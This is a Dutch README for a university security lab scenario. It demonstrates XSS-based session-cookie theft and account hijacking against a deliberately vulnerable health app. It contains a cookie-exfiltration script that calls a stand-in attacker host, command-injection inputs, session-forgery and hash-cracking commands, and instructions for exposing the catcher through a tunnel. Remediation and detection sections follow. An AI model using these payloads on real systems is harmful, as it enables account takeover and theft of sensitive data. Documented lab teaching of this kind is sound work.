# Session capture — XSS → cookie theft → session hijacking

**Scenario-uitbreiding PHANTOM-MED** · HealthBridge-lab · Security Expert (PXL)

Deze module demonstreert hoe een aanvaller de **session token** van een
inloggende gebruiker buitmaakt en daarmee diens account overneemt.

> **Over de term "Man-in-the-Middle"** — een klassieke MitM zet zich op het
> *netwerk* tussen gebruiker en server (TLS-interceptie met bv. mitmproxy +
> een geïnstalleerd certificaat). Omdat dat een geprepareerde client vereist,
> demonstreren we hier de **applicatie-laag-variant** die hetzelfde doel bereikt
> en volledig reproduceerbaar is: een **stored XSS**-payload die de session-cookie
> onderschept zodra het slachtoffer de pagina laadt. Het eindresultaat is identiek
> aan een MitM die een sessiecookie afvangt: sessieovername zonder wachtwoord.
> (Aanvullend: de lab-app draait lokaal over **HTTP**, dus de cookie reist in
> plaintext — op een gedeeld netwerk is hij ook met Wireshark/mitmproxy af te
> luisteren. Dat is het echte MitM-verband.)

---

## De twee ingebouwde kwetsbaarheden die dit mogelijk maken

| # | Kwetsbaarheid | Locatie | OWASP / CWE |
|---|---------------|---------|-------------|
| 0 | **Reflected XSS** — de `msg`-parameter op de loginpagina wordt ongeëscaped teruggegeven (door ZAP gevonden) | `app.py` (`/login`) + `login.html` | A03 / CWE-79 |
| 1a | **Stored XSS (banner)** — `/announcement` slaat een site-brede mededeling onbewerkt op en rendert die met `\| safe` op de **login- én dashboardpagina** | `app.py` (`/announcement`) + `login.html`/`dashboard.html` | A03 / CWE-79 |
| 1b | **Stored XSS (notes)** — `/notes` slaat invoer onbewerkt op en rendert met `\| safe` | `app.py` (`/notes`) + `templates/notes.html` | A03 / CWE-79 |
| 2 | **Session-cookie zonder HttpOnly** — leesbaar via `document.cookie` | `app.py` (`SESSION_COOKIE_HTTPONLY = False`) | A05 / CWE-1004 |

> **Twee injectiepunten.** De **banner** (`/announcement`) is het sterkste voor dit
> scenario: de payload verschijnt op de loginpagina en het dashboard, dus de
> cookie wordt opgevangen **precies wanneer een slachtoffer inlogt**. De **notes**-
> vector werkt wanneer het slachtoffer de berichtenpagina opent.

Zonder (2) zou JavaScript de session-cookie niet kunnen lezen — HttpOnly is dus
precies de verdediging die hier ontbreekt.

---

## De aanvalsketen

```
1. Aanvaller plaatst op /notes een bericht met een verborgen <script>
      <script>new Image().src="http://AANVALLER:9000/steal?c="+encodeURIComponent(document.cookie)</script>
2. Slachtoffer logt in en opent /notes
3. De browser van het slachtoffer voert het script uit
      -> document.cookie (session token) wordt naar de aanvaller gestuurd
4. Aanvaller zet de buitgemaakte cookie in zijn eigen browser
      -> ingelogd als het slachtoffer, zonder wachtwoord
```

MITRE ATT&CK: **T1539** (Steal Web Session Cookie), **T1550.004** (Use Alternate
Authentication Material: Web Session Cookie), **T1059.007** (JavaScript).

---

## Geautomatiseerde demo (één commando)

```bash
cd red-team/tools
pip install -r requirements.txt
python mitm_demo.py --url http://localhost:8080
```

Dit start een in-process cookie-catcher, plant de payload, simuleert het
slachtoffer, vangt de cookie op en bewijst de overname. Voorbeeld:

```
[1] AANVALLER plant stored-XSS payload via /notes
[2] SLACHTOFFER 'dr.peeters' logt in en opent /notes
[3] [CATCHER] cookie ontvangen: session=eyJ1c2VyIjoiZHIucGVldGVycyJ9...
[4] /dashboard: HTTP 200 — ingelogd als: dr.peeters
    [+] Sessie overgenomen: aanvaller is nu 'dr.peeters' zonder wachtwoord.
```

---

## De volledige keten: scan → vind XSS → capture bij login

1. **Scan** met OWASP ZAP (zie `red-team/scanning/README.md`). Het rapport toont
   **Cross Site Scripting (Reflected)** op de `msg`-parameter van de loginpagina.
   *(SQL Injection staat op PASS — die is verholpen.)*
2. **Gebruik** die XSS: `live_capture.py --vector reflected` maakt een geprepareerde
   login-link met de payload.
3. **Capture**: zodra het slachtoffer via die link inlogt, stuurt de payload de
   session-cookie naar de catcher en neemt de aanvaller de sessie over.

## Live demo — script wacht op een echte login (aanbevolen voor de video)

`live_capture.py` start de catcher en **wacht** tot een echt slachtoffer inlogt.
Zodra de cookie binnenkomt, neemt de aanvaller de sessie automatisch over.

```bash
cd red-team/tools

# Reflected-vector (standaard, = de door ZAP gevonden XSS): geprepareerde login-link
python live_capture.py --url http://localhost:8080 --vector reflected

# Banner-vector: stored XSS in de mededeling; vuurt op login + dashboard
python live_capture.py --url http://localhost:8080 --vector banner

# Notes-vector: stored XSS; vuurt wanneer het slachtoffer /notes opent
python live_capture.py --url http://localhost:8080 --vector notes
```

**Reflected (de scan-bevinding):** het script print een link als
`http://localhost:8080/login?msg=<payload>`. Stuur die naar het slachtoffer; wanneer
het in dat venster **inlogt**, onderschept de payload het inloggen, stuurt de
session-cookie naar de catcher (alleen de cookie, niet het wachtwoord) en de
aanvaller is binnen.

**Banner (stored):** plant de payload in de mededeling-banner; open daarna de app
in een (incognito-)venster en **log in** — zodra het dashboard laadt, wordt de
cookie opgevangen.

```
[1] Catcher luistert op 0.0.0.0:9000 (payload-doel: http://localhost:9000/steal)
[2] XSS-payload geplant via /notes
[3] WACHTEN... Log nu in een browser in als een slachtoffer en open 'Berichten'.
    wachten op login... (4s)
[+] COOKIE OPGEVANGEN van 127.0.0.1
    session = eyJ1c2VyIjoiYWRtaW4ifQ...
    inhoud  = {'user': 'admin'}
    [+] SESSIE OVERGENOMEN — ingelogd als 'admin' zonder wachtwoord.
```

Terwijl het script wacht: open **http://localhost:8080** in een (incognito-)venster,
log in als bv. `admin` / `admin123`, en klik op **Berichten**. Het script vangt
dan de cookie op en neemt de sessie over.

Opties: `--catcher-host <ip>` als het slachtoffer op een andere machine zit,
`--no-plant` als de payload er al staat, `--keep` om te blijven luisteren,
`--timeout <sec>` voor een maximale wachttijd.

---

## Handmatige live demo met een echte browser

`live_capture.py` start zélf een cookie-catcher en wacht op een echte login:

1. **Start de capture** (met de reflected-vector):
   ```bash
   python live_capture.py --url http://localhost:8080 --vector reflected
   ```
   Het script print een geprepareerde login-link met de XSS-payload.
2. **Slachtoffer** — open die link in een incognitovenster en log in als bv.
   `dr.peeters` / `Peeters!456`.
3. De payload leest `document.cookie` (geen HttpOnly) en stuurt de session token
   naar de catcher; het script neemt de sessie automatisch over en toont als wie.
4. **Of handmatig hergebruiken:** DevTools → Application → Cookies → waarde van
   `session` vervangen door de buitgemaakte waarde → refresh.

*(Tegen de HTTPS Azure-app: zet de catcher achter een HTTPS-tunnel en geef die mee
met `--catcher-url https://<jouw-ngrok>.ngrok-free.app/steal`.)*

---

## Vervolg: van sessie naar admin-overname

Met de buitgemaakte sessie zet de aanval zich voort op de app-laag — zonder de
cloud te raken:

1. **Command injection** op `/diagnostics` (handmatig in de browser). Het
   Host-veld wordt in een shell geplakt (`CWE-78`, RCE). We lezen de broncode:
   - `&& ls` → alle bestanden op de server
   - `&& cat app.py` → **`app.secret_key = 'healthbridge2024'`**

2. **FINALE — session forgery** met het gevonden secret:
   ```bash
   python session_demo.py --secret healthbridge2024 --user admin --url http://localhost:8080
   ```
   Omdat `secret_key` hardcoded is (`CWE-798`, OWASP A02), kan een geldige
   **admin**-cookie worden gesigneerd — **zonder** wachtwoord en **zonder** eerst
   een sessie te stelen. MITRE **T1078** (Valid Accounts).

> **Bijkomende bevindingen (niet in de demo):** dezelfde command injection kan ook
> de volledige `users`-tabel dumpen, en de wachtwoorden staan als **ongezouten
> MD5** (`CWE-916`) — offline kraakbaar (`hashcat -m 0`). Beide staan in het
> remediatie-rapport; de demo stopt bewust bij de admin-overname.

---

## Remediatie

| Kwetsbaarheid | Fix |
|---------------|-----|
| Session-cookie leesbaar door JS | `app.config['SESSION_COOKIE_HTTPONLY'] = True` (+ `SECURE` en `SAMESITE='Lax'`) |
| Reflected & stored XSS | Invoer escapen — verwijder `\| safe`; Jinja autoescaping aan laten |
| Command injection | Geen shell: `subprocess.run([...])` met argumentlijst + input-allowlist |
| Zwakke wachtwoord-hashing | bcrypt/Argon2 met per-gebruiker salt i.p.v. ongezouten MD5 |
| Hardcoded secret | `secret_key` uit Key Vault / env var, nooit in code |
| Cookie over HTTP | `SESSION_COOKIE_SECURE = True` + HTTPS afdwingen (App Service `httpsOnly`) |
| Verdediging in de diepte | Content-Security-Policy-header die inline scripts blokkeert |

---

## Detectie (blue team)

- **Netwerk/Sentinel:** uitgaande requests van cliënten naar een onbekend
  `/steal`-endpoint of een externe host met een `c=`-parameter die op een cookie lijkt.
- **App-logs:** `<script>`/`onerror=`/`document.cookie` in `/notes`-POSTs
  (sluit aan bij KQL-regel 09, uit te breiden met een XSS-patroon).
- **Preventie-signaal:** CSP-violations in `report-uri`.

> ⚠️ Alle bestanden in deze map zijn uitsluitend voor de eigen, geautoriseerde
> HealthBridge-labomgeving.
